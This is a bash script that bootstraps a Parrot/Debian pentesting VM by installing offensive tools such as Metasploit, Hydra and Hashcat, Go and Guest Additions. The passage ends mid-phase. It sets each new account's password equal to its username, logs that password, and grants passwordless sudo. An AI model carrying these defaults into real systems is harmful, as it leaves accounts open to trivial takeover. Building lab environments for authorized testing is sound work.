#!/bin/bash
# ============================================
# Automated Pentesting Environment Bootstrap
# Debian/Ubuntu/Parrot Compatible
# Author: Jamie Loring
# Last updated: 2026-12-06
# ============================================
# ============================================
# DISCLAIMER: This tool is for authorized testing only.
# Request permission before use. Stay legal.
# ============================================

set -euo pipefail

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
LIME='\033[1;92m'
NC='\033[0m'

# Capture original user before sudo
ORIGINAL_USER="${SUDO_USER:-$USER}"
[[ "$ORIGINAL_USER" == "root" ]] && ORIGINAL_USER=""

# Logging functions
log_info() { echo -e "${GREEN}[+]${NC} $1"; }
log_warn() { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }
log_section() { echo -e "\n${CYAN}[*] $1${NC}"; }
log_skip() { echo -e "${BLUE}[~]${NC} $1"; }
log_success() { echo -e "${GREEN}[✓]${NC} $1"; }

# Check if running as root
if [[ $EUID -ne 0 ]]; then
    log_error "This script must be run as root (use sudo)"
    exit 1
fi

# Log file
LOG_FILE="/var/log/shellshock-install.log"
exec 1> >(tee -a "$LOG_FILE")
exec 2>&1

# Prevent all interactive prompts from apt/dpkg/needrestart
export DEBIAN_FRONTEND=noninteractive
export NEEDRESTART_MODE=a
APT_OPTS=(-y -qq -o Dpkg::Options::="--force-confdef" -o Dpkg::Options::="--force-confold")

# Username validation
validate_username() {
    local username="$1"

    # Format check
    if ! [[ "$username" =~ ^[a-z_][a-z0-9_-]{0,31}$ ]]; then
        log_error "Invalid username format. Must start with lowercase letter or underscore."
        return 1
    fi

    # Reserved system usernames (including Parrot's default 'user')
    local reserved=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail"
                    "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "nobody" "user")

    for reserved_name in "${reserved[@]}"; do
        if [[ "$username" == "$reserved_name" ]]; then
            log_error "Cannot use reserved system username: $username"
            return 1
        fi
    done

    return 0
}

# Check if command exists
command_exists() {
    command -v "$1" &>/dev/null
}

# Check if package is installed
package_installed() {
    dpkg -l "$1" 2>/dev/null | grep -q "^ii"
}

# Universal archive extractor
extract_archive() {
    local file="$1"
    if [[ ! -f "$file" ]]; then
        log_error "'$file' is not a valid file"
        return 1
    fi

    case "$file" in
        *.tar.bz2)   tar xjf "$file"     ;;
        *.tar.gz)    tar xzf "$file"     ;;
        *.tar.xz)    tar xJf "$file"     ;;
        *.bz2)       bunzip2 "$file"     ;;
        *.rar)       unrar e "$file"     ;;
        *.gz)        gunzip "$file"      ;;
        *.tar)       tar xf "$file"      ;;
        *.tbz2)      tar xjf "$file"     ;;
        *.tgz)       tar xzf "$file"     ;;
        *.zip)       unzip -q "$file"    ;;
        *.Z)         uncompress "$file"  ;;
        *.7z)        7z x "$file"        ;;
        *)
            log_error "'$file' cannot be extracted via extract_archive()"
            return 1
            ;;
    esac

    log_info "Extracted: $(basename $file)"
    return 0
}

# Safe download with retry
safe_download() {
    local url="$1"
    local output="$2"
    local name=$(basename "$output")

    if [[ -f "$output" ]]; then
        log_skip "$name already exists"
        return 0
    fi

    if wget --timeout=30 --tries=3 --no-verbose "$url" -O "$output" 2>&1 | tee -a "$LOG_FILE"; then
        log_info "Downloaded: $name"
        return 0
    else
        log_warn "Failed to download: $name (non-critical)"
        return 1
    fi
}

# Safe git clone
safe_clone() {
    local url="$1"
    local dest="$2"
    local name=$(basename "$dest")

    if [[ -d "$dest/.git" ]]; then
        log_skip "$name already cloned"
        return 0
    fi

    if git clone --depth 1 "$url" "$dest" 2>&1 | tee -a "$LOG_FILE"; then
        log_info "Cloned: $name"
        return 0
    else
        log_warn "Failed to clone: $name"
        return 1
    fi
}

# Resolve the download URL of a GitHub release asset.
#   gh_release_asset <owner/repo> <regex matched against asset names>
# Uses the GitHub API (set GITHUB_TOKEN to avoid the 60 req/hour anonymous limit).
gh_release_asset() {
    local repo="$1" pattern="$2"
    local auth=()
    [[ -n "${GITHUB_TOKEN:-}" ]] && auth=(-H "Authorization: Bearer $GITHUB_TOKEN")
    curl -fsSL "${auth[@]}" "https://api.github.com/repos/$repo/releases/latest" 2>/dev/null \
        | jq -r --arg re "$pattern" '.assets[]?.browser_download_url | select(test($re))' 2>/dev/null \
        | head -n1 || true
}

# Download a GitHub release asset to a path.
#   gh_release_download <owner/repo> <regex> <output path>
gh_release_download() {
    local repo="$1" pattern="$2" output="$3" url
    url=$(gh_release_asset "$repo" "$pattern")
    if [[ -z "$url" ]]; then
        log_warn "No release asset matching '$pattern' in $repo"
        return 1
    fi
    if curl -fsSL --retry 3 --connect-timeout 30 "$url" -o "$output"; then
        return 0
    fi
    log_warn "Download failed: $url"
    rm -f "$output"
    return 1
}

# Install an apt package only if the distro's repos actually carry it.
apt_install_if_available() {
    local pkg
    for pkg in "$@"; do
        if package_installed "$pkg"; then
            log_skip "$pkg already installed"
        elif apt-cache show "$pkg" &>/dev/null; then
            apt-get install "${APT_OPTS[@]}" "$pkg" 2>&1 | tee -a "$LOG_FILE" \
                && log_info "Installed: $pkg" || log_warn "Failed to install: $pkg (non-critical)"
        else
            return 1
        fi
    done
    return 0
}

# Run a command as the target (non-root) user with a login environment.
as_user() {
    su - "$USERNAME" -c "$*"
}

# ============================================
# WELCOME BANNER
# ============================================

# Extended color definitions
RED='\033[38;5;196m'
ORANGE='\033[38;5;208m'
YELLOW='\033[38;5;226m'
GREEN='\033[38;5;46m'
CYAN='\033[38;5;51m'
BLUE='\033[38;5;21m'
MAGENTA='\033[38;5;201m'
PURPLE='\033[38;5;135m'
RESET='\033[0m'
NC='\033[0m'

clear
printf "\n"
printf "${RED} ____  ${ORANGE}_     ${YELLOW}     ${GREEN}_ _ ${CYAN}____  ${BLUE}_     ${MAGENTA}       ${PURPLE}_    ${RESET}\n"
printf "${RED}/ ___| ${ORANGE}| |__ ${YELLOW} ___ ${GREEN}| | |${CYAN}/ ___| ${BLUE}| |__ ${MAGENTA} ___   ${PURPLE}___| | __${RESET}\n"
printf "${RED}\\\\___ \\\\ ${ORANGE}| '_ \\\\${YELLOW}/ _ \\\\${GREEN}| | |${CYAN}\\\\___ \\\\ ${BLUE}| '_ \\\\${MAGENTA}/ _ \\\\ ${PURPLE}/ __| |/ /${RESET}\n"
printf "${RED} ___) |${ORANGE}| | | ${YELLOW} __/ ${GREEN}| | |${CYAN} ___) |${BLUE}| | | ${MAGENTA}| (_) |${PURPLE}| (__|   < ${RESET}\n"
printf "${RED}|____/ ${ORANGE}|_| |_${YELLOW}\\\\___|${GREEN}|_|_|${CYAN}|____/ ${BLUE}|_| |_${MAGENTA}|\\\\___/ ${PURPLE}\\\\___|_|\\\\_\\\\${RESET}\n"
printf "${RESET}\n"
printf "${CYAN}═══════════════════════════════════════════════════════════${RESET}\n"
printf "${GREEN}                    ShellShock Framework${RESET}\n"
printf "${CYAN}═══════════════════════════════════════════════════════════${RESET}\n"
printf "\n"
printf "${PURPLE}            A love letter to pentesting${RESET}\n"
printf "${MAGENTA}                  by Jamie Loring${RESET}\n"
printf "${NC}\n\n"

# Check if running as 'user' account
if [[ "${USER:-}" == "user" ]] || [[ "${SUDO_USER:-}" == "user" ]]; then
    echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo -e "${YELLOW}                    IMPORTANT NOTICE                         ${NC}"
    echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo -e "${RED}You are currently logged in as the 'user' account.${NC}"
    echo ""
    echo -e "This script will:"
    echo -e "  ${GREEN}1.${NC} Create a NEW dedicated pentesting user account"
    echo -e "  ${GREEN}2.${NC} Install and configure all tools"
    echo -e "  ${GREEN}3.${NC} Disable the default 'user' account for security"
    echo ""
    echo -e "${YELLOW}After installation, you MUST:${NC}"
    echo -e "  • Log out of the 'user' account"
    echo -e "  • Log in with your new pentesting account"
    echo ""
    echo -e "${CYAN}Press ENTER to continue...${NC}"
    read -r
    echo ""
fi

# Username prompt with explicit warning
DEFAULT_USERNAME="$ORIGINAL_USER"
[[ -z "$DEFAULT_USERNAME" ]] && DEFAULT_USERNAME="pentester"
[[ "$DEFAULT_USERNAME" == "user" ]] && DEFAULT_USERNAME="pentester"

echo -e "${CYAN}━━━ Pentesting User Account Setup ━━━${NC}"
echo ""
echo -e "${YELLOW}RESERVED NAMES (cannot be used):${NC}"
echo -e "  root, daemon, user, www-data, nobody, and other system accounts"
echo ""
echo -e "${GREEN}Suggested usernames:${NC}"
echo -e "  pentester, hacker, redteam, blueteam, your_name"
echo ""

while true; do
    read -p "Enter NEW pentesting username [default: $DEFAULT_USERNAME]: " USERNAME
    USERNAME="${USERNAME:-$DEFAULT_USERNAME}"

    # Extra check for 'user' with explicit error
    if [[ "$USERNAME" == "user" ]]; then
        echo ""
        log_error "Cannot use 'user' as username!"
        log_error "The 'user' account is Parrot's default and will be disabled after setup."
        log_error "Please choose a different username."
        echo ""
        continue
    fi

    validate_username "$USERNAME" && break
    echo ""
done

export USERNAME
export USER_HOME="/home/$USERNAME"
export ACTUAL_USER="$USERNAME"
mkdir -p "$USER_HOME"

echo ""
log_info "Target username: ${GREEN}$USERNAME${NC}"
log_info "Password will be: ${GREEN}$USERNAME${NC}"
log_info "Home directory: ${GREEN}$USER_HOME${NC}"
echo ""

# Final confirmation with clear messaging
if id "user" &>/dev/null; then
    echo -e "${YELLOW}NOTE:${NC} The default 'user' account will be ${RED}disabled${NC} after installation."
    echo -e "      You will need to log in as ${GREEN}$USERNAME${NC} after reboot."
    echo ""
fi

log_warn "This will install pentesting tools and configure the system."
log_warn "Smart detection enabled - existing installations will be skipped."
echo ""
read -p "Continue? (y/n): " -n 1 -r
echo ""
if [[ ! $REPLY =~ ^[Yy]$ ]]; then
    log_error "Installation cancelled"
    exit 1
fi

# ============================================
# PHASE 1: SYSTEM PREPARATION
# ============================================
log_section "Phase 1: System Preparation"

# Ensure package lists are up to date
log_info "Updating package lists..."
apt-get update -qq

# Install chrony for time synchronization
if ! command_exists chronyc; then
    log_info "Installing chrony for time synchronization..."
    DEBIAN_FRONTEND=noninteractive apt-get install -y -qq chrony 2>&1 | grep -v "warning:" || true
fi

# Start and enable chrony service
if command_exists chronyc; then
    log_info "Starting chrony service..."
    systemctl enable chrony 2>/dev/null || true
    systemctl restart chrony 2>/dev/null || true

    # Wait a moment for sync to start
    sleep 2

    # Force immediate time sync
    log_info "Forcing time synchronization..."
    chronyc makestep 2>&1 | tee -a "$LOG_FILE" || log_warn "chronyc makestep failed (non-critical)"

    # Check sync status
    if chronyc tracking 2>&1 | grep -q "Leap status.*Normal"; then
        log_success "Time synchronized successfully"
    else
        log_warn "Time sync status unclear, continuing anyway..."
    fi
else
    log_warn "chrony not available, skipping time sync"
fi

# Critical MATE desktop packages — pinned to survive apt upgrades
# Parrot updates have been known to rip these out as collateral damage
MATE_CRITICAL_PACKAGES=(
    "caja"
    "caja-common"
    "mate-desktop"
    "mate-panel"
    "mate-session-manager"
    "mate-settings-daemon"
)

# Pin before upgrade
log_info "Pinning critical MATE desktop packages before upgrade..."
for pkg in "${MATE_CRITICAL_PACKAGES[@]}"; do
    if dpkg -l "$pkg" 2>/dev/null | grep -q "^ii"; then
        apt-mark hold "$pkg" 2>/dev/null && log_info "Pinned: $pkg" || log_warn "Could not pin: $pkg"
    fi
done

# Upgrade system packages — full-upgrade (not plain upgrade) so kernel bumps
# actually land. Kernel updates ship as new package names (e.g.
# linux-image-7.0.13+parrot7-amd64 vs -7.0.9), which plain `apt-get upgrade`
# silently keeps back since it never installs/removes packages. full-upgrade
# is what's needed to stay kernel-current on a fresh install.
log_info "Upgrading system packages (full-upgrade, kernel included)..."
DEBIAN_FRONTEND=noninteractive NEEDRESTART_MODE=a apt-get full-upgrade -y -qq \
    -o Dpkg::Options::="--force-confdef" \
    -o Dpkg::Options::="--force-confold" \
    --fix-missing 2>&1 | tee -a "$LOG_FILE" || log_warn "Some packages could not be upgraded (mirror issues), continuing..."

# Unpin after upgrade
log_info "Releasing package pins..."
for pkg in "${MATE_CRITICAL_PACKAGES[@]}"; do
    apt-mark unhold "$pkg" 2>/dev/null || true
done

# Verify MATE desktop integrity — reinstall anything that got yanked
log_info "Verifying MATE desktop integrity..."
MATE_MISSING=()
for pkg in "${MATE_CRITICAL_PACKAGES[@]}"; do
    if ! dpkg -l "$pkg" 2>/dev/null | grep -q "^ii"; then
        MATE_MISSING+=("$pkg")
    fi
done

if [[ ${#MATE_MISSING[@]} -gt 0 ]]; then
    log_warn "MATE packages missing after upgrade, reinstalling: ${MATE_MISSING[*]}"
    DEBIAN_FRONTEND=noninteractive apt-get install -y "${MATE_MISSING[@]}" 2>&1 | tee -a "$LOG_FILE"
    log_info "MATE desktop packages restored"
else
    log_info "MATE desktop integrity verified — all packages present"
fi

# ============================================
# PHASE 2: VIRTUALBOX GUEST ADDITIONS
# ============================================
log_section "Phase 2: VirtualBox Guest Additions"

# Detect if running in VirtualBox
IS_VIRTUALBOX=false
if dmidecode -s system-product-name 2>/dev/null | grep -qi "VirtualBox"; then
    IS_VIRTUALBOX=true
    log_info "VirtualBox VM detected (via dmidecode)"
elif lspci 2>/dev/null | grep -qi "VirtualBox"; then
    IS_VIRTUALBOX=true
    log_info "VirtualBox VM detected (via lspci)"
fi

if [[ "$IS_VIRTUALBOX" == "true" ]]; then
    # Check if Guest Additions are already installed (multiple methods)
    VBOX_ALREADY_INSTALLED=false
    if command_exists VBoxClient; then
        VBOX_ALREADY_INSTALLED=true
    elif dpkg -l virtualbox-guest-utils 2>/dev/null | grep -q "^ii"; then
        VBOX_ALREADY_INSTALLED=true
    elif [[ -f /usr/sbin/VBoxService ]]; then
        VBOX_ALREADY_INSTALLED=true
    elif lsmod | grep -q vboxguest; then
        VBOX_ALREADY_INSTALLED=true
    fi

    if [[ "$VBOX_ALREADY_INSTALLED" == "true" ]]; then
        INSTALLED_VER=$(VBoxClient --version 2>/dev/null | head -n1 || echo "unknown")
        log_skip "VirtualBox Guest Additions already installed ($INSTALLED_VER) — skipping"
    else
        log_info "Installing VirtualBox Guest Additions..."

        # Install build dependencies first
        log_info "Installing build dependencies..."
        BUILD_DEPS="build-essential dkms linux-headers-$(uname -r) gcc make perl"
        if DEBIAN_FRONTEND=noninteractive apt-get install -y -qq $BUILD_DEPS 2>&1 | tee -a "$LOG_FILE"; then
            log_info "Build dependencies installed"
        else
            log_warn "Some build dependencies failed to install"
        fi

        # Detect VirtualBox version with multiple methods
        log_info "Detecting VirtualBox version..."
        VBOX_VERSION=""

        # Method 1: dmidecode system-version
        if [[ -z "$VBOX_VERSION" ]]; then
            VBOX_VERSION=$(dmidecode -s system-version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -n1 || true)
        fi

        # Method 2: Try bios-version
        if [[ -z "$VBOX_VERSION" ]]; then
            VBOX_VERSION=$(dmidecode -s bios-version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -n1 || true)
        fi

        # Method 3: Check if VBoxControl exists
        if [[ -z "$VBOX_VERSION" ]] && command_exists VBoxControl; then
            VBOX_VERSION=$(VBoxControl --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -n1 || true)
        fi

        if [[ -z "$VBOX_VERSION" ]]; then
            VBOX_VERSION="7.1.4"
            log_warn "Could not auto-detect version, using $VBOX_VERSION"
        else
            log_info "VirtualBox version: $VBOX_VERSION"
        fi

        # Download Guest Additions ISO
        ISO_URL="https://download.virtualbox.org/virtualbox/${VBOX_VERSION}/VBoxGuestAdditions_${VBOX_VERSION}.iso"
        ISO_FILE="/tmp/VBoxGuestAdditions_${VBOX_VERSION}.iso"

        if [[ -f "$ISO_FILE" ]]; then
            log_skip "ISO already downloaded"
        else
            log_info "Downloading Guest Additions ISO..."
            log_info "URL: $ISO_URL"

            if wget --progress=bar:force --timeout=60 "$ISO_URL" -O "$ISO_FILE" 2>&1 | tee -a "$LOG_FILE"; then
                log_info "Download complete"
            else
                log_warn "Download failed, trying fallback version 7.1.4..."
                ISO_URL="https://download.virtualbox.org/virtualbox/7.1.4/VBoxGuestAdditions_7.1.4.iso"

                if wget --progress=bar:force --timeout=60 "$ISO_URL" -O "$ISO_FILE" 2>&1 | tee -a "$LOG_FILE"; then
                    VBOX_VERSION="7.1.4"
                    log_info "Fallback download complete"
                else
                    log_warn "Guest Additions download failed, skipping (non-critical)"
                    ISO_FILE=""
                fi
            fi
        fi

        # Install if ISO downloaded successfully
        if [[ -n "$ISO_FILE" ]] && [[ -f "$ISO_FILE" ]]; then
            # Verify ISO size
            ISO_SIZE=$(stat -c%s "$ISO_FILE" 2>/dev/null || echo "0")
            if [[ "$ISO_SIZE" -lt 10000000 ]]; then
                log_warn "Downloaded ISO is too small ($ISO_SIZE bytes), skipping"
                rm -f "$ISO_FILE"
            else
                log_info "ISO size: $(numfmt --to=iec $ISO_SIZE)"

                # Mount and install
                MOUNT_POINT="/mnt/vbox-guest-additions"
                mkdir -p "$MOUNT_POINT"

                # Unmount if already mounted
                if mountpoint -q "$MOUNT_POINT" 2>/dev/null; then
                    log_info "Unmounting existing mount..."
                    umount "$MOUNT_POINT" 2>/dev/null || true
                fi

                if mount -o loop "$ISO_FILE" "$MOUNT_POINT" 2>&1 | tee -a "$LOG_FILE"; then
                    log_info "ISO mounted at $MOUNT_POINT"

                    # Run installer
                    if [[ -f "$MOUNT_POINT/VBoxLinuxAdditions.run" ]]; then
                        log_info "Running VBoxLinuxAdditions.run..."
                        cd "$MOUNT_POINT"

                        if sh VBoxLinuxAdditions.run --nox11 2>&1 | tee -a "$LOG_FILE"; then
                            log_success "Guest Additions installed successfully"
                            VBOX_INSTALL_SUCCESS=true
                        else
                            EXIT_CODE=$?
                            if [[ $EXIT_CODE -eq 2 ]]; then
                                log_warn "Guest Additions installed with warnings (non-critical)"
                                VBOX_INSTALL_SUCCESS=true
                            else
                                log_warn "Guest Additions installation had issues (exit code: $EXIT_CODE)"
                                VBOX_INSTALL_SUCCESS=false
                            fi
                        fi
                        cd /
                    else
                        log_warn "VBoxLinuxAdditions.run not found in ISO"
                        VBOX_INSTALL_SUCCESS=false
                    fi

                    # Cleanup mount
                    umount "$MOUNT_POINT" 2>/dev/null || log_warn "Could not unmount $MOUNT_POINT"
                    rmdir "$MOUNT_POINT" 2>/dev/null || true
                else
                    log_warn "Could not mount ISO"
                    VBOX_INSTALL_SUCCESS=false
                fi

                # Cleanup ISO
                rm -f "$ISO_FILE"

                # Verify installation
                if [[ "${VBOX_INSTALL_SUCCESS:-false}" == "true" ]]; then
                    if lsmod | grep -q vboxguest; then
                        log_success "vboxguest kernel module loaded"
                    else
                        log_warn "vboxguest module not loaded yet (will load after reboot)"
                    fi
                fi
            fi
        fi
    fi
else
    log_skip "Not a VirtualBox VM, skipping Guest Additions"
fi

# ============================================
# PHASE 3: CORE PACKAGES
# ============================================
log_section "Phase 3: Installing Core Packages"

CORE_PACKAGES=(
    # Essential
    "curl" "wget" "git" "vim" "nano" "unzip" "p7zip-full"
    "apt-transport-https" "ca-certificates" "gnupg" "lsb-release" "jq"
    "pass" "gocryptfs"

    # Dependencies for Python modules (aioquic, cryptography, gmpy2, etc.)
    "libssl-dev" "python3-dev" "libffi-dev" "libxml2-dev" "libxslt1-dev" "libjpeg-dev" "libpq-dev"
    "libgmp-dev" "libmpfr-dev" "libmpc-dev" "libkrb5-dev"

    # Shells
    "tmux"

    # Build tools
    "build-essential" "gcc" "g++" "make" "cmake" "pkg-config"

    # Python
    "python3" "python3-pip" "python3-venv" "pipx"

    # Ruby
    "ruby" "ruby-dev"

    # Network tools
    "nmap" "masscan" "netcat-traditional" "socat" "tcpdump" "wireshark" "tshark"
    "bind9-dnsutils" "whois" "ldap-utils" "openssl" "openvpn"

    # Kerberos client + clock-skew fixes (KRB_AP_ERR_SKEW on AD boxes)
    "krb5-user" "faketime"

    # Web tools (dirb/wfuzz dropped: unmaintained, covered by ffuf/feroxbuster/gobuster)
    "nikto" "sqlmap" "whatweb" "cewl"

    # Node.js (Playwright dependency + general tooling)
    "nodejs" "npm"

    # Proxying & pivoting
    "proxychains4" "sshpass"

    # Binary analysis & debugging
    "gdb" "gdbserver" "ltrace" "strace" "patchelf" "nasm"

    # Forensics & steganography
    "binwalk" "steghide" "libimage-exiftool-perl" "foremost" "pngcheck"

    # Cross-compilation (Windows exploits)
    "mingw-w64"
    "osslsigncode"

    # Containers (compose is needed for BloodHound CE)
    "docker.io"

    # Shell upgrade helper
    "rlwrap"

    # Additional enumeration
    "enum4linux" "nbtscan" "onesixtyone" "netdiscover" "smbmap"

    # Other tools
    "john" "hashcat" "hydra" "nfs-common" "snmp" "ftp"
    "exploitdb" "metasploit-framework"
)

log_info "Installing core packages (this may take a while)..."
for package in "${CORE_PACKAGES[@]}"; do
    if package_installed "$package"; then
        log_skip "$package already installed"
    else
        if apt-get install "${APT_OPTS[@]}" "$package" 2>&1 | tee -a "$LOG_FILE"; then
            log_info "Installed: $package"
        else
            log_warn "Failed to install: $package (non-critical)"
        fi
    fi
done

# Optional packages — names differ between Debian 12/13, Kali and Parrot, or the
# package only exists in pentest-distro repos. Each entry is "pkg1|pkg2|...":
# the first name the repos carry gets installed.
OPTIONAL_PACKAGES=(
    "smbclient"
    "cifs-utils"
    "docker-compose"
    "ntpsec-ntpdate|ntpdate"
    "freerdp3-x11|freerdp2-x11"
    "seclists"
    "wordlists"
    "rustscan"
    "wpscan"
    "burpsuite"
)
log_info "Installing optional packages..."
for entry in "${OPTIONAL_PACKAGES[@]}"; do
    IFS='|' read -ra candidates <<< "$entry"
    installed=false
    for package in "${candidates[@]}"; do
        if package_installed "$package"; then
            log_skip "$package already installed"; installed=true; break
        fi
        if apt-cache show "$package" &>/dev/null; then
            apt-get install "${APT_OPTS[@]}" "$package" 2>&1 | tee -a "$LOG_FILE" \
                && log_info "Installed: $package" \
                || log_warn "Could not install: $package (optional, skipping)"
            installed=true; break
        fi
    done
    $installed || log_skip "Not in repos: ${candidates[*]} (optional)"
done

# Docker daemon (BloodHound CE, throwaway services)
systemctl enable --now docker 2>/dev/null || log_warn "Could not enable docker service"

# ============================================
# PHASE 4: USER ACCOUNT CONFIGURATION
# ============================================
log_section "Phase 4: User Account Configuration"

# Create user if doesn't exist
if id "$USERNAME" &>/dev/null; then
    log_skip "User $USERNAME already exists"
else
    log_info "Creating user: $USERNAME"

    # Ensure docker group exists
    if ! getent group docker > /dev/null; then
        groupadd docker
        log_info "Created docker group"
    fi

    # Create user with bash first (zsh may not be in PATH yet)
    useradd -m -s /bin/bash -G sudo,docker "$USERNAME"

    # Set password to match username
    echo "$USERNAME:$USERNAME" | chpasswd
    log_info "User created with password: $USERNAME"
fi

# Add to groups if not already member
for group in sudo docker; do
    if ! id -nG "$USERNAME" | grep -qw "$group"; then
        usermod -aG "$group" "$USERNAME"
        log_info "Added $USERNAME to $group group"
    fi
done

# Passwordless sudo
SUDOERS_FILE="/etc/sudoers.d/$USERNAME"
if [[ ! -f "$SUDOERS_FILE" ]]; then
    echo "$USERNAME ALL=(ALL) NOPASSWD:ALL" > "$SUDOERS_FILE"
    chmod 440 "$SUDOERS_FILE"
    log_info "Configured passwordless sudo"
fi

# Create directory structure
log_info "Creating directory structure..."
mkdir -p "$USER_HOME"/{tools/{repos,scripts,windows},engagements,wordlists,.config,Desktop}

# Set ownership immediately
chown -R "$USERNAME":"$USERNAME" "$USER_HOME"
log_success "Set ownership of $USER_HOME to $USERNAME"

# ============================================
# ENCRYPTION AT REST: engagements
# ============================================
# Whole-disk LUKS encryption (set up at OS-install time — see
# autoinstall/preseed-luks.cfg) is transparent and covers everything, so it's
# always preferred. It can't be retrofitted onto an already-installed disk by
# this script, though, so when it isn't present we fall back to a per-directory
# gocryptfs vault for ~/engagements (loot/creds/hashes) instead of leaving that
# data as plaintext. The shell functions in Phase 12 auto-detect which case
# applies, so `htb-new`/`htb` behave the same either way — no vault, no friction,
# when whole-disk encryption already has it covered.
ENGAGEMENTS_CIPHER="$USER_HOME/.engagements.cipher"

VAULT_OK=false
if lsblk -o TYPE -rn 2>/dev/null | grep -qx crypt; then
    FDE_ACTIVE=true
    log_success "Whole-disk encryption (LUKS/dm-crypt) detected — engagements/ is already covered, skipping per-directory vault"
else
    FDE_ACTIVE=false
    log_warn "No whole-disk encryption detected on this system."
    log_warn "ShellShock can't retrofit whole-disk encryption onto an existing install — for that, reinstall the OS using autoinstall/preseed-luks.cfg (see README)."
    log_info "Falling back to a per-directory encrypted vault for ~/engagements"

    mkdir -p "$ENGAGEMENTS_CIPHER"
    chown "$USERNAME":"$USERNAME" "$ENGAGEMENTS_CIPHER"

    if [[ -f "$ENGAGEMENTS_CIPHER/gocryptfs.conf" ]]; then
        log_skip "Engagements vault already initialized"
    else
        log_info "Setting up encrypted vault for engagement data (gocryptfs)"
        echo -e "${YELLOW}Engagement data (loot, creds, hashes) will be encrypted at rest.${NC}"
        echo -e "${YELLOW}Choose a vault passphrase now — you'll re-enter it each session via 'unlock-engagements'.${NC}"
        # Earlier `read -n 1` prompts leave the Enter keypress in the input
        # buffer, which gocryptfs then read as an empty passphrase. Drain it,
        # read from the real terminal, and retry instead of silently moving on.
        while read -r -t 0.1 -n 10000 _discard; do :; done < /dev/tty 2>/dev/null || true
        for attempt in 1 2 3; do
            if sudo -u "$USERNAME" gocryptfs -init "$ENGAGEMENTS_CIPHER" < /dev/tty; then
                log_success "Initialized encrypted engagements vault at $ENGAGEMENTS_CIPHER"
                break
            fi
            log_warn "Vault setup failed (attempt $attempt/3) — passphrase must be non-empty and entered twice identically"
        done
    fi
    if [[ -f "$ENGAGEMENTS_CIPHER/gocryptfs.conf" ]]; then
        VAULT_OK=true
    else
        VAULT_OK=false
        log_error "Engagements vault NOT created — ~/engagements is UNENCRYPTED. Fix later with: gocryptfs -init ~/.engagements.cipher"
    fi
fi

# ============================================
# PHASE 5: GO INSTALLATION
# ============================================
log_section "Phase 5: Installing Go with Proper PATH Configuration"

# Install (or upgrade to) the latest stable Go. Tools like nuclei/httpx track
# the newest Go release closely, so a pinned toolchain goes stale fast.
GO_FALLBACK_VERSION="go1.27.4"
case "$(dpkg --print-architecture)" in
    arm64) GO_ARCH="arm64" ;;
    *)     GO_ARCH="amd64" ;;
esac
GO_LATEST=$(curl -fsSL --connect-timeout 15 "https://go.dev/VERSION?m=text" 2>/dev/null | head -n1 || true)
[[ "$GO_LATEST" =~ ^go[0-9]+\.[0-9]+(\.[0-9]+)?$ ]] || GO_LATEST="$GO_FALLBACK_VERSION"
GO_CURRENT=""
[[ -x /usr/local/go/bin/go ]] && GO_CURRENT=$(/usr/local/go/bin/go env GOVERSION 2>/dev/null || true)

if [[ "$GO_CURRENT" == "$GO_LATEST" ]]; then
    log_skip "Go already current: $GO_CURRENT"
elif [[ -n "$GO_CURRENT" ]] && [[ "$(printf '%s\n%s\n' "$GO_CURRENT" "$GO_LATEST" | sort -V | tail -n1)" == "$GO_CURRENT" ]]; then
    log_skip "Go $GO_CURRENT is newer than $GO_LATEST — leaving it"
else
    log_info "Installing Go $GO_LATEST (was: ${GO_CURRENT:-none})..."
    GO_TARBALL="/tmp/$GO_LATEST.linux-$GO_ARCH.tar.gz"
    if curl -fsSL --retry 3 "https://go.dev/dl/$GO_LATEST.linux-$GO_ARCH.tar.gz" -o "$GO_TARBALL"; then
        # Go's docs require removing the old tree first — extracting over it breaks the toolchain
        rm -rf /usr/local/go
        tar -C /usr/local -xzf "$GO_TARBALL"
        rm -f "$GO_TARBALL"
    else
        log_error "Failed to download Go $GO_LATEST"
    fi
fi

# Layer 1: /etc/environment (system-wide)
log_info "Configuring Go PATH (system-wide)..."
if ! grep -q "/usr/local/go/bin" /etc/environment; then
    sed -i 's|PATH="\(.*\)"|PATH="/usr/local/go/bin:\1"|' /etc/environment
fi

# Layer 2: /etc/profile.d/golang.sh (all shells)
cat > /etc/profile.d/golang.sh << 'EOF'
export GOROOT=/usr/local/go
export GOPATH=$HOME/go
export PATH=$GOROOT/bin:$GOPATH/bin:$PATH
EOF
chmod +x /etc/profile.d/golang.sh
log_info "Created /etc/profile.d/golang.sh"

# Layer 3: User shells
for shell_rc in "$USER_HOME/.bashrc"; do
    touch "$shell_rc"
    if ! grep -q "GOROOT" "$shell_rc"; then
        cat >> "$shell_rc" << 'EOF'

# Go configuration
export GOROOT=/usr/local/go
export GOPATH=$HOME/go
export PATH=$GOROOT/bin:$GOPATH/bin:$PATH
EOF
        log_info "Added Go PATH to $(basename $shell_rc)"
    fi
done

# Source for immediate use
source /etc/profile.d/golang.sh
export PATH="/usr/local/go/bin:$USER_HOME/go/bin:$PATH"

# Verify Go installation
if /usr/local/go/bin/go version &>/dev/null; then
    log_success "Go installed: $(/usr/local/go/bin/go version)"
else
    log_error "Go installation failed"
    exit 1
fi

# Create go directory
mkdir -p "$USER_HOME/go/bin"
chown -R "$USERNAME":"$USERNAME" "$USER_HOME/go"

# ============================================
# PHASE 6: SHELL CONFIGURATION & ZSH REMOVAL
# ============================================
log_section "Phase 6: Shell Configuration & ZSH Removal"

# Purge ZSH completely (causes command truncation during engagements)
log_info "Removing ZSH and related packages..."
ZSH_PACKAGES=(
    "zsh" "zsh-common" "zsh-dev"
    "zsh-autosuggestions" "zsh-syntax-highlighting"
)

for pkg in "${ZSH_PACKAGES[@]}"; do
    if package_installed "$pkg"; then
        log_info "Purging $pkg..."
